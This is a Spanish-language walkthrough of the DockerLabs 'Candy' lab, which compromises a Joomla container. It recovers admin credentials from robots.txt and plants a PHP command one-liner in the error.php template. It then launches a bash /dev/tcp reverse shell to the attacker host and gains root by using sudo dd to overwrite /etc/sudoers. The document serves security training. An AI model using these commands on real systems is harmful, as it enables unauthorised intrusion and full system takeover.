# Candy
Laboratorio para practicar la explotación de un CMS Joomla, accediendo al panel de administración e inyectando una reverse shell.
# Write-up — Hacking en Joomla (DockerLabs)

> Máquina vulnerable basada en **Joomla** desplegada sobre Docker.
> Recorrido completo del compromiso: desde el descubrimiento inicial hasta la obtención de **root**.
>
> **Objetivo:** `172.17.0.2`

---

## 🕵️ Reconocimiento

Arrancamos lanzando un barrido de puertos con **Nmap** para mapear la superficie expuesta.

```bash
sudo nmap -p- -sS -sCV --min-rate 3000 --open $target
```

El resultado deja a la vista el puerto **80 (HTTP)**, y el servicio delata que se trata de un **Joomla**. Como estamos ante un CMS (gestor de contenidos), echamos un vistazo a la web sin encontrar nada llamativo a simple vista. El salto lo da el clásico `robots.txt`, donde aparece un usuario `admin` acompañado de un hash.

```
http://172.17.0.2/robots.txt
```

![Escaneo nmap](images/01-nmap-y-reverse-shell.png)

![Contenido de robots.txt](images/03-robots-txt.png)

Con ese hash en la mano, tiramos de **CyberChef** y su módulo **Magic**, que se encarga de identificar y revertir la codificación automáticamente. El resultado es la contraseña en claro: `sanluis12345`.

```
https://gchq.github.io/CyberChef/
```

De vuelta al `robots.txt`, nos fijamos en la ruta `/administrator`, que corresponde al panel de acceso del CMS. Allí probamos las credenciales recuperadas y conseguimos autenticarnos como `admin`.

```
Username: admin
Password: sanluis12345
```

![Panel de login de Joomla](images/02-panel-login.png)

---

## 🚪 Intrusión

Ya dentro del panel, seguimos la ruta **System > Administrator Templates > Atum Details > error.php**. En ese fichero `error.php` insertamos un **one-liner** en PHP que nos abra la puerta a la ejecución de comandos.

![Edición de la plantilla error.php](images/05-rce-plantilla.png)

Para validar que funciona, llamamos al fichero modificado añadiendo el parámetro `?cmd=id`. La respuesta confirma que tenemos ejecución remota de comandos.

```
http://172.17.0.2/administrator/templates/atum/error.php?cmd=id
```

A continuación dejamos **netcat** escuchando en el puerto `4444` desde la máquina atacante y, a través de la misma vía, nos devolvemos una shell inversa.

```bash
nc -lnvp 4444
```

```
http://172.17.0.2/administrator/templates/atum/error.php?cmd=bash -c "bash -i >%26 /dev/tcp/172.17.0.1/4444 0>%261"
```

---

## 🔓 Escalada de Privilegios

Con la conexión entrante ya tenemos presencia en el sistema. Estabilizamos la TTY y empezamos por lo de siempre: `sudo -l` y la búsqueda de binarios SUID, por si hubiera algún permiso mal asignado.

```bash
sudo -l
find / -perm -4000 -ls 2>/dev/null
```

Ninguno de los dos caminos habituales da fruto, y rebuscar en directorios típicos como `/tmp`, `/srv`, `/opt` o `/mnt` tampoco aporta nada. Ampliando la búsqueda con `find` hacia ficheros de texto, damos con uno que llama la atención.

```bash
find / -name '*.txt' -ls 2>/dev/null
```

Se trata de `otro_caramelo.txt`, que guarda información sensible: nada menos que la contraseña del usuario `luisillo`, `luisillosuperpassword`.

```bash
cat /var/backups/hidden/otro_caramelo.txt
```

Con esa credencial saltamos de usuario y pasamos a ser `luisillo`.

```bash
su luisillo
```

Dentro de su home encontramos un fichero oculto `.otro_caramelo` con el mismo contenido que el anterior, pero lo realmente útil llega al revisar `sudo -l`: `luisillo` puede ejecutar el binario `dd` como root.

```bash
sudo -l
```

`dd` ejecutado como root nos permite escribir sobre cualquier fichero del sistema. Aprovechándolo, inyectamos una regla en `/etc/sudoers` que nos habilita a lanzar cualquier binario con privilegios de root.

```bash
echo 'luisillo ALL=(ALL:ALL) ALL' | sudo /bin/dd of=/etc/sudoers
```

Finalmente, con `sudo bash -p` obtenemos una shell como **root**.

```bash
sudo bash -p
```

🏁 **Máquina comprometida por completo.**

---

> ⚠️ **Aviso legal:** este write-up corresponde a un entorno de laboratorio controlado y de uso educativo (DockerLabs). Realizar estas acciones sobre sistemas sin autorización explícita es ilegal.
